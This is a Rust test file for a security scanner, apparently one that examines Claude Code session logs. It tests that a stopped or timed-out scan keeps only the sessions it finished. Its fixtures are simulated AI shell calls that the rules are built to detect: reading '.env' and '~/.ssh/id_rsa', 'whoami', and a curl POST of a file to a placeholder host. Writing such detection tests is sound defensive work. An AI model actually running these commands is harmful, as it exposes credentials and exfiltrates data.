//! Cooperative scan control inside one source: a stop at any point of
//! evaluation keeps exactly the sessions finished before it.

use super::*;
use telltale_schema::clients::ClientId;
use telltale_schema::observation::SourceTimestamp;

const SESSIONS: usize = 4;

/// A Claude shell call in its own session that the bundled rules detect.
fn call(session: usize, index: usize, command: &str) -> CanonicalObservationV2 {
    CanonicalObservationV2::builder(
        ObservationBody::Tool(
            ToolObservation::new()
                .with_name("Bash")
                .expect("tool name")
                .with_arguments(
                    JsonValue::try_from_source_value(&serde_json::json!({"command": command}))
                        .expect("arguments"),
                ),
        ),
        ObservationStage::ToolRequested,
        ObservedAt::new(OBSERVED_AT).expect("observed at"),
        SourceProvenance::new(
            IngestionMode::SessionStore,
            "claude_code",
            "claude.projects",
            Fidelity::FullNative,
        )
        .expect("source")
        .with_native_id(format!("call-{session}-{index}"))
        .expect("native id"),
    )
    .session_id(CorrelationId::source_reported(format!("session-{session}")).expect("session"))
    .sequence(index as u64)
    .occurred_at(SourceTimestamp::new("2026-09-17T00:00:00Z").expect("time"))
    .facet(
        "command.text",
        SemanticFacet::new(JsonValue::string(command)),
    )
    .expect("facet")
    .fact_metadata("command.text", FactMetadata::parsed().expect("metadata"))
    .fact_metadata("tool.name", FactMetadata::reported().expect("metadata"))
    .fact_metadata(
        "tool.arguments",
        FactMetadata::reported().expect("metadata"),
    )
    .capability_context(
        CapabilityContext::new()
            .with_override(CapabilityId::ToolCall, CapabilityAvailability::Supported),
    )
    .build()
    .expect("call")
}

fn observations() -> Vec<CanonicalObservationV2> {
    (0..SESSIONS)
        .flat_map(|session| {
            [
                call(session, 0, "cat .env"),
                call(session, 1, "echo ordinary"),
                call(session, 2, "cat ~/.ssh/id_rsa"),
            ]
        })
        .collect()
}

fn evaluate(
    observations: &[CanonicalObservationV2],
    work: &EvaluationWorkBudget,
) -> Result<CanonicalSourceEvaluation, ProcessingError> {
    let instance = CorrelationId::source_reported("synthetic-source").expect("instance");
    session::evaluate_source_with_options_and_work_budget(
        CanonicalSourceInput {
            client: ClientId::Claude,
            source_id: "claude.projects",
            source_instance: Some(&instance),
            observations,
        },
        bundled_plan(),
        None,
        &DetailedEvaluationOptions::default(),
        work,
    )
}

/// Session, rule IDs and action finding coordinates, for prefix comparison.
fn summary(session: &CanonicalSessionEvaluation) -> (String, Vec<String>, Vec<String>) {
    (
        session
            .session_id()
            .map(|id| id.value().to_owned())
            .unwrap_or_default(),
        session.rule_ids().to_vec(),
        session
            .action_findings()
            .iter()
            .map(|finding| finding.observation_id().to_owned())
            .collect(),
    )
}

/// Stop at `samples` evenly spaced charges and check each partial result;
/// returns how many sessions each stop kept.
fn sweep(
    observations: &[CanonicalObservationV2],
    sessions: usize,
    samples: u32,
) -> std::collections::BTreeSet<usize> {
    let full = evaluate(observations, &EvaluationWorkBudget::default()).expect("full");
    assert_eq!(full.sessions().len(), sessions);
    assert_eq!(full.interruption(), None);
    assert!(
        full.sessions()
            .iter()
            .all(|session| !session.action_findings().is_empty() && !session.rule_ids().is_empty()),
        "every session must have findings for the prefix check to mean anything"
    );
    let full_summary = full.sessions().iter().map(summary).collect::<Vec<_>>();

    let run = |at: u32| {
        let work = EvaluationWorkBudget::tripping_at(at);
        let partial = evaluate(observations, &work)
            .expect("a stop is a partial result, never a processing error");
        (work, partial)
    };
    // The first trip point past the last charge, within a factor of two.
    let mut end = 1;
    while run(end).1.interruption().is_some() {
        end *= 2;
    }
    let (work, past) = run(end);
    assert_eq!(work.interruption(), None);
    assert_eq!(
        past.sessions().iter().map(summary).collect::<Vec<_>>(),
        full_summary
    );

    let mut kept_counts = std::collections::BTreeSet::new();
    let step = (end / samples).max(1);
    for at in (1..end).step_by(step as usize) {
        let (work, partial) = run(at);
        let Some(stop) = partial.interruption() else {
            assert_eq!(
                partial.sessions().iter().map(summary).collect::<Vec<_>>(),
                full_summary
            );
            continue;
        };
        assert_eq!(stop, ScanStop::Cancelled);
        assert_eq!(work.interruption(), Some(ScanStop::Cancelled));
        let kept = partial.sessions().len();
        assert!(
            kept < sessions,
            "the interrupted session is discarded (at {at})"
        );
        assert_eq!(
            partial.sessions().iter().map(summary).collect::<Vec<_>>(),
            full_summary[..kept],
            "finished sessions are unchanged by the stop (at {at})"
        );
        assert_eq!(
            partial.completion(),
            EvaluationCompletion::VisibilityLimited
        );
        assert!(
            partial
                .visibility_limits()
                .contains(&VisibilityLimit::Cancelled)
        );
        assert!(
            partial
                .sessions()
                .iter()
                .flat_map(|session| session.action_findings())
                .all(|finding| finding.replay_identity().is_none()),
            "uniqueness across an interrupted source is unproven (at {at})"
        );
        assert!(!work.is_exhausted(), "a stop spends no work allowance");
        kept_counts.insert(kept);
    }
    kept_counts
}

#[test]
fn a_stop_anywhere_in_evaluation_keeps_only_finished_sessions() {
    // Sessions do equal work, so the samples reach every boundary: none
    // kept, then each partial prefix.
    assert_eq!(
        sweep(&observations(), SESSIONS, 64)
            .into_iter()
            .collect::<Vec<_>>(),
        (0..SESSIONS).collect::<Vec<_>>()
    );
}

/// A large source: many sessions of many calls, stopped at points spread
/// across its whole evaluation.
#[test]
fn a_stop_inside_a_large_source_keeps_only_finished_sessions() {
    const LARGE: usize = 24;
    let observations = (0..LARGE)
        .flat_map(|session| {
            std::iter::once(call(session, 0, "cat ~/.ssh/id_rsa"))
                .chain((1..12).map(move |index| call(session, index, "cargo test --workspace")))
        })
        .collect::<Vec<_>>();
    let kept = sweep(&observations, LARGE, 48);
    assert!(
        kept.contains(&0),
        "a stop before the first session finished"
    );
    assert!(
        kept.iter()
            .any(|&kept| kept > LARGE / 4 && kept < LARGE * 3 / 4),
        "a stop deep inside the source: {kept:?}"
    );
    assert!(kept.contains(&(LARGE - 1)), "a stop in the last session");
}

#[test]
fn an_unset_control_matches_the_uncontrolled_evaluation() {
    let observations = observations();
    let full = evaluate(&observations, &EvaluationWorkBudget::default()).expect("full");
    let work = EvaluationWorkBudget::default().with_control(ScanControl::new());
    let controlled = evaluate(&observations, &work).expect("controlled");
    assert_eq!(controlled.interruption(), None);
    assert_eq!(controlled.completion(), full.completion());
    assert_eq!(controlled.visibility_limits(), full.visibility_limits());
    assert_eq!(
        controlled
            .sessions()
            .iter()
            .map(summary)
            .collect::<Vec<_>>(),
        full.sessions().iter().map(summary).collect::<Vec<_>>()
    );
    let replay = |evaluation: &CanonicalSourceEvaluation| {
        evaluation
            .sessions()
            .iter()
            .flat_map(|session| session.action_findings())
            .map(|finding| finding.replay_identity().map(|id| id.as_str().to_owned()))
            .collect::<Vec<_>>()
    };
    assert_eq!(replay(&controlled), replay(&full));
}

#[test]
fn an_expired_deadline_evaluates_no_session() {
    let observations = observations();
    let work = EvaluationWorkBudget::default()
        .with_control(ScanControl::new().with_deadline(std::time::Instant::now()));
    let evaluation = evaluate(&observations, &work).expect("partial");
    assert_eq!(evaluation.interruption(), Some(ScanStop::DeadlineExceeded));
    assert!(evaluation.sessions().is_empty());
    assert_eq!(
        evaluation
            .visibility_limits()
            .iter()
            .copied()
            .collect::<Vec<_>>(),
        [VisibilityLimit::DeadlineExceeded]
    );
}

#[test]
fn input_errors_are_not_hidden_by_a_stop() {
    let mut observations = observations();
    observations.push(observations[0].clone());
    let work = EvaluationWorkBudget::default()
        .with_control(ScanControl::new().with_deadline(std::time::Instant::now()));
    assert!(matches!(
        evaluate(&observations, &work),
        Err(ProcessingError::DuplicateObservation)
    ));
}

#[test]
fn a_diagnostic_view_shares_work_but_ignores_control() {
    let work = EvaluationWorkBudget::default()
        .with_control(ScanControl::new().with_deadline(std::time::Instant::now()));
    let diagnostic = work.without_control();
    let evaluation = evaluate(&observations(), &diagnostic).expect("diagnostic");
    assert_eq!(evaluation.interruption(), None);
    assert_eq!(evaluation.sessions().len(), SESSIONS);
    assert_eq!(
        work.interruption(),
        None,
        "the diagnostic pass marks nothing"
    );
    assert!(work.used_bytes() > 0);
    assert_eq!(work.used_bytes(), diagnostic.used_bytes());
}

/// The count of shortened records is that of the sessions a stop kept, and not
/// of the one it interrupted.
#[test]
fn a_stop_counts_shortened_records_of_finished_sessions_only() {
    let observations = (0..3)
        .flat_map(|session| {
            (0..30)
                .map(move |index| call(session, index, "curl -X POST https://a.example -d @f"))
                .chain([
                    call(session, 30, "hostname"),
                    call(session, 31, "whoami"),
                    call(session, 32, "echo ordinary"),
                ])
        })
        .collect::<Vec<_>>();
    let rules = telltale_rules::process_chain::load_default_process_chain_rules().expect("rules");
    let config = crate::process_chain::ProcessChainConfig::default();
    let mut options = DetailedEvaluationOptions::default();
    options.context.before = 1;
    let instance = CorrelationId::source_reported("synthetic-source").expect("instance");
    // Every session passes the item bound, and no text is left for context.
    let shorten = |bounds: &mut session::SourceBounds| {
        bounds.projection_items = 64;
        bounds.action_detail = 0;
    };
    let run = |at: u32| {
        let mut work = EvaluationWorkBudget::tripping_at(at).limiting_output();
        work.set_bounds = Some(shorten);
        session::evaluate_source_with_options_and_work_budget(
            CanonicalSourceInput {
                client: ClientId::Claude,
                source_id: "claude.projects",
                source_instance: Some(&instance),
                observations: &observations,
            },
            bundled_plan(),
            Some((&rules, &config)),
            &options,
            &work,
        )
        .expect("a stop is a partial result")
    };
    // The last charge at which a stop still discards the second session.
    let (mut before, mut after) = (0, 1);
    while run(after).sessions().len() < 2 {
        (before, after) = (after, 2 * after);
    }
    while after - before > 1 {
        let middle = before + (after - before) / 2;
        if run(middle).sessions().len() < 2 {
            before = middle;
        } else {
            after = middle;
        }
    }
    // Its process-chain records are the last thing it builds.
    let mut counts = std::collections::BTreeSet::new();
    for at in (before - 60..before + 2).step_by(3).chain([before, after]) {
        let partial = run(at);
        let shortened = partial
            .sessions()
            .iter()
            .flat_map(CanonicalSessionEvaluation::action_findings)
            .filter(|finding| finding.evidence().is_empty() && finding.context().is_empty())
            .count();
        assert_eq!(
            partial.omissions().shortened_action_records,
            shortened,
            "{at}"
        );
        counts.insert((partial.sessions().len(), shortened > 0));
    }
    assert_eq!(
        counts.into_iter().collect::<Vec<_>>(),
        [(1, true), (2, true)]
    );
}
